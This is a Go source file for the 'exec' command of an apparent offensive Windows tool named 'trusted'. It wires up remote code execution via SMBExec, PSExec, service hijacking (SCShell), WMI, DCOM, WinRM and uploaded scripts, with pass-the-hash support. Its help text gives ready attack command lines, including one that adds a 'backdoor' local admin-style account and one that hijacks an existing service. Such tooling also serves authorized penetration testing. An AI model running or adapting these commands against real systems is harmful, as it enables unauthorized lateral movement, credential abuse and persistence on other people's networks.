package main

import (
	"fmt"
	"os"
	"time"

	"github.com/loudmumble/trusted/pkg/exec"
	"github.com/spf13/cobra"
)

var execCmd = &cobra.Command{
	Use:   "exec <method> <command>",
	Short: "Remote execution via multiple techniques — SMBExec, PSExec, SCShell, WMIExec, DCOMExec, WinRS, PowerShell, Python, BAT",
	Long: `Multi-method remote code execution framework for Windows targets.

Methods:
  smbexec    - Create temporary service whose binary path IS the command (no disk artifact)
  psexec     - Upload binary via SMB then execute via service (--local-file required)
  scshell    - Hijack existing service binary path (--service required), no binary upload
  wmiexec    - Execute via WMI Win32_Process.Create over DCOM (no service creation)
  dcomexec   - Execute via DCOM interface (MMC20, ShellWindows, or ShellBrowserWindow)
  winrs      - Execute via WinRM (WS-Management) remote shell (port 5985)
  powershell - Execute PowerShell command via WinRM / PSRP (port 5985)
  python     - Upload and execute a Python script (--script-file or inline)
  bat        - Upload and execute a batch file (--script-file or inline)

Output collection (wmiexec, smbexec, scshell):
  Redirect output with:  cmd.exe /c whoami > C:\Windows\Temp\out.txt
  Then retrieve it with: --read-output --output-file C:\Windows\Temp\out.txt

Examples:
  trusted exec smbexec "whoami" -t dc01 -d corp.local -u admin -p pass
  trusted exec wmiexec "ipconfig /all" -t dc01 -d corp.local -u admin -H <hash> --read-output
  trusted exec winrs "hostname" -t 10.0.0.5 -d corp.local -u admin -p pass
  trusted exec powershell "Get-ADUser -Filter *" -t dc01 -d corp.local -u admin -p pass
  trusted exec psexec "net user backdoor P@ss! /add" -t ws01 --local-file ./service.exe
  trusted exec scshell "cmd.exe /c whoami" -t ws01 --service XblGameSave
  trusted exec dcomexec "calc.exe" -t ws01 --dcom-variant mmc20
  trusted exec python -t ws01 --script-file ./enum.py
  trusted exec bat -t ws01 --script-file ./run.bat`,
	Args: cobra.MinimumNArgs(1),
	RunE: func(cmd *cobra.Command, args []string) error {
		methodStr := args[0]
		command := ""
		if len(args) > 1 {
			command = args[1]
		}

		method, err := exec.ParseMethod(methodStr)
		if err != nil {
			return err
		}

		target, _ := cmd.Flags().GetString("target")
		if target == "" {
			return fmt.Errorf("--target / -t is required")
		}

		domain, _ := cmd.Flags().GetString("domain")
		username, _ := cmd.Flags().GetString("username")
		password, _ := cmd.Flags().GetString("password")
		hash, _ := cmd.Flags().GetString("hash")
		timeout, _ := cmd.Flags().GetInt("timeout")
		shareFlag, _ := cmd.Flags().GetString("share")
		svcFlag, _ := cmd.Flags().GetString("service")
		localFile, _ := cmd.Flags().GetString("local-file")
		remoteName, _ := cmd.Flags().GetString("remote-name")
		winrmPort, _ := cmd.Flags().GetInt("winrm-port")
		httpsFlag, _ := cmd.Flags().GetBool("https")
		scriptFile, _ := cmd.Flags().GetString("script-file")
		remoteTemp, _ := cmd.Flags().GetString("remote-temp")
		deleteAfter, _ := cmd.Flags().GetBool("delete-after")
		dcomVariant, _ := cmd.Flags().GetString("dcom-variant")
		outputFile, _ := cmd.Flags().GetString("output-file")
		readOutput, _ := cmd.Flags().GetBool("read-output")
		jsonOut, _ := cmd.Flags().GetBool("json")

		cfg := &exec.ExecConfig{
			Target:      target,
			Domain:      domain,
			Username:    username,
			Password:    password,
			Hash:        hash,
			Timeout:     time.Duration(timeout) * time.Second,
			ShareName:   shareFlag,
			ServiceName: svcFlag,
			LocalFile:   localFile,
			RemoteName:  remoteName,
			WinRMPort:   winrmPort,
			HTTPS:       httpsFlag,
			ScriptFile:  scriptFile,
			RemoteTemp:  remoteTemp,
			DeleteAfter: deleteAfter,
			DCOMVariant: exec.DCOMVariant(dcomVariant),
			OutputFile:  outputFile,
			ReadOutput:  readOutput,
		}

		result, err := exec.Execute(method, command, cfg)
		if err != nil {
			return err
		}

		if jsonOut {
			fmt.Printf(`{"method":%q,"target":%q,"command":%q,"exit_code":%d,"output":%q}`+"\n",
				result.Method, result.Target, result.Command, result.ExitCode, result.Output)
		} else {
			if result.Output != "" {
				fmt.Print(result.Output)
			} else {
				fmt.Printf("[+] Execution dispatched via %s on %s\n", result.Method, result.Target)
			}
			if result.ExitCode != 0 {
				os.Exit(result.ExitCode)
			}
		}
		return nil
	},
}

func init() {
	rootCmd.AddCommand(execCmd)

	execCmd.Flags().StringP("target", "t", "", "Target host (hostname or IP)")
	execCmd.Flags().StringP("domain", "d", "", "Domain")
	execCmd.Flags().StringP("username", "u", "", "Username")
	execCmd.Flags().StringP("password", "p", "", "Password")
	execCmd.Flags().StringP("hash", "H", "", "NT hash for pass-the-hash")
	execCmd.Flags().Int("timeout", 30, "Timeout in seconds")
	execCmd.Flags().String("share", "", "SMB share for PSExec (default: ADMIN$)")
	execCmd.Flags().String("service", "", "Existing service name to hijack (SCShell)")
	execCmd.Flags().String("local-file", "", "Local binary to upload (PSExec)")
	execCmd.Flags().String("remote-name", "", "Filename on target (PSExec; auto-generated if empty)")
	execCmd.Flags().Int("winrm-port", 0, "WinRM port (default: 5985 HTTP, 5986 HTTPS)")
	execCmd.Flags().Bool("https", false, "Use HTTPS for WinRM (port 5986)")
	execCmd.Flags().String("script-file", "", "Local script file to upload (Python/BAT)")
	execCmd.Flags().String("remote-temp", `C:\Windows\Temp`, "Remote temp directory for output/scripts")
	execCmd.Flags().Bool("delete-after", false, "Delete uploaded files after execution")
	execCmd.Flags().String("dcom-variant", "mmc20", "DCOM variant: mmc20 | shellwindows | shellbrowser")
	execCmd.Flags().String("output-file", "", "Remote file to read output from (absolute path)")
	execCmd.Flags().Bool("read-output", false, "Retrieve command output from --output-file via SMB")
	execCmd.Flags().Bool("json", false, "JSON output")
}
